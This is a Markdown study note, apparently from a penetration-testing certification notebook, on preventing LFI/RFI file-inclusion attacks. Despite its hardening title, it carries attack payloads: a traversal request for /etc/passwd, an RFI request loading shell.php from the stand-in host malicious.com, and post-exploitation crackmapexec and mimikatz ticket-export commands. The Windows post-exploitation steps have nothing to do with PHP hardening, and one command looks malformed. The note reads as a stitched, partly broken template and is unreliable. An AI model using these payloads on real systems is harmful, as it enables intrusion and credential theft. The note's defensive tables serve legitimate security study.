---
tags:
  - cpts
  - penetration-testing
  - file-inclusion-prevention
date: "2023-10-15"
status: complete
difficulty: intermediate
---

# Prevention & Hardening

> **🎯 Objective:** Learn comprehensive security measures to prevent file inclusion vulnerabilities and harden systems against LFI/RFI attacks.

---

## 📋 Overview

Comprehensive security measures to prevent file inclusion vulnerabilities and harden systems against LFI/RFI attacks. This includes secure coding practices, web server configuration hardening, WAF protection, container security, monitoring and logging, and continuous security testing.

**Key Concepts:**
- Secure Coding Practices
- Web Server Configuration Hardening
- Web Application Firewall (WAF) Protection
- Container Security & Isolation
- Monitoring and Logging

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV -p80,443 <target_ip>
```

### Service-Specific Enumeration
```bash
nikto -h http://<target_ip> -Tuning 5
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| LFI/RFI vulnerabilities in PHP applications | Unauthorized file access and code execution | High |
| Weak web server configurations | Increased risk of exploitation | Medium |

### Misconfiguration Checklist
- [ ] Allow URL inclusion is enabled (`allow_url_include`)
- [ ] Dangerous functions are not disabled (`disable_functions`)
- [ ] Directory listing protection is missing

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: LFI via PHP Inclusion
```bash
http://<target_ip>/index.php?page=../../../../etc/passwd
```

### Attack Vector 2: RFI via Remote File Inclusion
```bash
http://<target_ip>/index.php?file=http://malicious.com/shell.php
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
crackmapexec win <ip> -u <user> -p <pass>
```

### Persistence & Lateral Movement
```bash
mimikatz.exe "sekurlsa::tickets /export" exit
```

---

## 🗺️ Exam Mental Model

```text
Prevention & Hardening
├── Secure Coding Practices
│   ├── Input Validation and Sanitization
│   │   ├── Whitelist Approach
│   │   └── basename() Function
├── Web Server Configuration Hardening
│   ├── PHP Configuration (php.ini)
│   └── Apache/Nginx Hardening
├── WAF Protection
│   └── ModSecurity Rules
├── Container Security & Isolation
└── Monitoring and Logging
```

> [!SUCCESS] Prevention Rule of Thumb
> Always disable dangerous functions in PHP configurations to prevent LFI/RFI attacks.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| LFI via PHP Inclusion | Monitor for directory traversal patterns in logs | Disable URL inclusion and use secure coding practices |
| RFI via Remote File Inclusion | Use WAF rules to block remote file requests | Harden web server configurations |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Secure coding practices are crucial for preventing LFI/RFI vulnerabilities.
> 2. Web server configuration hardening is essential to restrict dangerous functions and protect against directory traversal attacks.
> 3. WAF rules can effectively block common patterns of LFI/RFI attacks.

---

## 🔗 Related Topics

- [[Secure Coding Practices]]
- [[Web Server Configuration Hardening]]
- [[WAF Protection]]

---

## 🧪 Practice

- [ ] HTB Room: File Inclusion
- [ ] CTF Challenge: Secure PHP Application